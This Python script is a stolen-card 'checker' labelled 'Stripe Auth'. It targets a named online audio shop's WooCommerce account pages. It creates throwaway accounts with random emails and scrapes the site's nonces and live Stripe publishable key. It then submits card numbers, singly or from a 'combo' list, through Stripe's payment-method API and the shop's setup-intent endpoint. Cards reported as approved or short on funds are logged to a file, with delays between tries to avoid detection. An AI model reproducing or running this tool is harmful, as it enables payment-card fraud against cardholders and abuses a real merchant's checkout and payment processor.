import requests
import re
import string
from fake_useragent import UserAgent
import random
import pyfiglet
import time
from faker import Faker

def xst(P):
	try:
		n = P.split('|')[0]
		mm=P.split('|')[1]
		yy=P.split('|')[2][-2:]
		cvc=P.split('|')[3].replace('\n', '')
		P=P.replace('\n', '')
	except:
		return 'Enfint Card Nomber'
	r = requests.Session()
	ua = UserAgent()
	fa = Faker()
	
	headers = {
	    'authority': 'ultimateear.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'user-agent': ua.random,
	}
	
	response = r.get('https://ultimateear.com/my-account/', cookies=r.cookies, headers=headers)
	
	if response.status_code != 200:
		return f"Site returned {response.status_code}"
	
	reg_nonce = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', response.text)
	if not reg_nonce:
		return "Register nonce not found"
	reg_nonce = reg_nonce.group(1)
            
	name = 'mark'
	domain = 'gmail.com'
	number = random.randint(10000,99999)
	suffix = ''.join(random.choices(string.ascii_lowercase, k=3))
	email = f"{name}{number}{suffix}@{domain}"
	
	headers = {
	    'authority': 'ultimateear.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'cache-control': 'max-age=0',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://ultimateear.com',
	    'referer': 'https://ultimateear.com/my-account/',
	    'user-agent': ua.random,
	}
	
	data = {
	    'email': email,
	    'honey_1785022366': '',
	    'wc_order_attribution_session_entry': 'https://ultimateear.com/my-account/',
	    'wc_order_attribution_user_agent': ua.random,
	    'woocommerce-register-nonce': reg_nonce,
	    '_wp_http_referer': '/my-account/',
	    'register': 'Register',
	}
	
	response = r.post('https://ultimateear.com/my-account/', cookies=r.cookies, headers=headers, data=data)
	
	headers = {
	    'authority': 'ultimateear.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'referer': 'https://ultimateear.com/my-account/',
	    'user-agent': ua.random,
	}
	
	response = r.get('https://ultimateear.com/my-account/payment-methods/', cookies=r.cookies, headers=headers)
	
	headers = {
	    'authority': 'ultimateear.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'referer': 'https://ultimateear.com/my-account/payment-methods/',
	    'user-agent': ua.random,
	}
	
	response = r.get('https://ultimateear.com/my-account/add-payment-method/', cookies=r.cookies, headers=headers)
	
	add_nonce = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', response.text)
	if not add_nonce:
		return "Setup intent nonce not found"
	add_nonce = add_nonce.group(1)
	
	pk_live = re.search(r'(pk_live_[A-Za-z0-9_-]+)', response.text)
	if not pk_live:
		pk_live = re.search(r'pk_live_[A-Za-z0-9_-]+', response.text)
	if not pk_live:
		return "pk_live not found"
	pk_live = pk_live.group(1) if isinstance(pk_live.group(1), str) else pk_live.group(0)
	
	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'user-agent': ua.random,
	}
	
	data = {
		'type': 'card',
		'card[number]': n,
		'card[cvc]': cvc,
		'card[exp_year]': yy,
		'card[exp_month]': mm,
		'allow_redisplay': 'unspecified',
		'billing_details[address][postal_code]': fa.postcode(),
		'billing_details[address][country]': 'US',
		'payment_user_agent': 'stripe.js/b6feaa70de; stripe-js-v3/b6feaa70de; payment-element; deferred-intent',
		'referrer': 'https://ultimateear.com',
		'key': pk_live,
		'_stripe_version': '2025-09-30.clover',
	}
	
	response = r.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	headers = {
	    'authority': 'ultimateear.com',
	    'accept': '*/*',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'origin': 'https://ultimateear.com',
	    'referer': 'https://ultimateear.com/my-account/add-payment-method/',
	    'user-agent': ua.random,
	    'x-requested-with': 'XMLHttpRequest',
	}
	
	data = {
	    'action': 'wc_stripe_create_and_confirm_setup_intent',
	    'wc-stripe-payment-method': pm,
	    'wc-stripe-payment-type': 'card',
	    '_ajax_nonce': add_nonce,
	}
	
	response = r.post('https://ultimateear.com/wp-admin/admin-ajax.php', cookies=r.cookies, headers=headers, data=data)
	
	try:
		resp_json = response.json()
		
		if resp_json.get('success') == True:
			return "APPROVED"
		if 'data' in resp_json and 'error' in resp_json['data']:
			error_msg = resp_json['data']['error'].get('message', '')
			
			if 'insufficient funds' in error_msg.lower():
				return "Insufficient funds"
				
			elif 'declined' in error_msg.lower():
				return f"DECLINED: {error_msg}"
			elif 'already attached' in error_msg.lower():
				return "Already attached"
			elif 'requires action' in error_msg.lower():
				return "3D Secure"
			else:
				return f"ERROR: {error_msg}"
	except Exception:
		try:
			resp_text = response.text.lower()
			if 'success' in resp_text or 'true' in resp_text:
				return "APPROVED"
			elif 'declined' in resp_text:
				return "DECLINED"
			else:
				return f"UNKNOWN - Response: {response.text[:100]}"
		except Exception as e:
			return f"ERROR: {str(e)}"
		
if __name__ == '__main__':
	Getat = 'Stripe Auth'
	print(f'Cheker {Getat}\n\n\n')
	Br = input('Enter Numer (Manual : 1 - Combo : 2) : ')
	if Br == '1':
		try:
		    while True:
		        ar = input('Enter Card ( n | mm | yy | cvc ): ')
		        resulti = xst(ar)
		        if 'APPROVED' in resulti or 'Insufficient funds' in resulti:
		            with open('Approved Card.txt', "a") as f:
		                f.write(ar +f': {resulti} > {Getat}\n')
		
		        print('Response: ' + resulti)
		        time.sleep(5)
		except Exception as e:
		    print('Error -', e)
	else:
		noy = 0
		cr = input('Enter Name Combo: ')
		with open(cr, "r") as f:
			crads = f.read().splitlines()
			print('Wait Checking Your Card ...\n')
			for P in crads:
				noy += 1
				try:
					resulti = xst(P)
				except Exception as e:
					resulti = f'Erorr {e}'
				if 'APPROVED' in resulti or 'Insufficient funds' in resulti:
					with open('Approved Card.txt', "a") as f:
						f.write(P + f': {resulti} > {Getat}\n') 
				print(f'[{noy}] ' + P + '  >>  ' + resulti)
				time.sleep(7)